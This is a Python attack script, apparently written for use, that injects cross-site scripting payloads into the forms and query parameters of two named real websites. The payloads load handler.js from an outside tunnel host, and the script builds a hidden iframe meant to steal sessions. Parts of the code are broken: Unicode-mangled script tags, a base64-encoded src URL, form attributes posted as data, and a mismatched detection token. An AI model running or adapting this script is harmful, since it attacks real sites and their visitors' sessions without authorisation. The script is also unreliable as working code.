import requests

import threading

import base64  # Add this import

from urllib.parse import urlparse, urljoin

from bs4 import BeautifulSoup


class XSSScanner:

    def __init__(self, target_url):

        self.target_url = target_url

        self.session = requests.Session()

        self.exploit_url = "https://f71d625b64781f.lhr.life/handler.js"


    def get_forms(self):

        try:

            response = self.session.get(self.target_url)

            soup = BeautifulSoup(response.text, 'html.parser')

            return soup.find_all('form')

        except:

            return []


    def inject_xss(self, form_data):

        # Fixed base64 encoding - using base64 module properly

        encoded_payload = base64.b64encode(self.exploit_url.encode()).decode('utf-8')

        payload = f"<scrīpt src={encoded_payload}></scrīpt>"


        # Bypass XSS filter by splitting script tag

        for param in form_data:

            form_data[param] = payload


        try:

            response = self.session.post(self.target_url, data=form_data)

            if self.exploit_url in response.text:

                print(f"[+] Vulnerable: {self.target_url}")

                self.exploit_victim()

        except Exception as e:

            print(f"[-] Error: {str(e)}")


    def exploit_victim(self):

        # Inject iframe to steal session

        iframe = f'<iframe src="{self.exploit_url}" style="display:none;"></iframe>'

        print(f"[!] Injecting exploit iframe:\n{iframe}")


def scan_xss(url):

    scanner = XSSScanner(url)

    forms = scanner.get_forms()


    if not forms:

        print("[!] No forms found. Trying direct GET injection...")

        payload = f"<scrīpt src=//f71d625b64781f.lhr.life/handler.js></scrīpt>"

        response = requests.get(url, params={"q": payload})

        if "8beadac1ea02b2" in response.text:

            print(f"[+] GET XSS vulnerability found at {url}")

            scanner.exploit_victim()

    else:

        [threading.Thread(target=scanner.inject_xss, args=(form.attrs,)).start() for form in forms]


if __name__ == "__main__":

    targets = ["https://kcaa.or.ke/?option=com_content&view=", "http://www.mebkenya.com:80/index.php?option=com_content&view=article&id=58&Itemid=85"]

    [threading.Thread(target=scan_xss, args=(url,)).start() for url in targets]



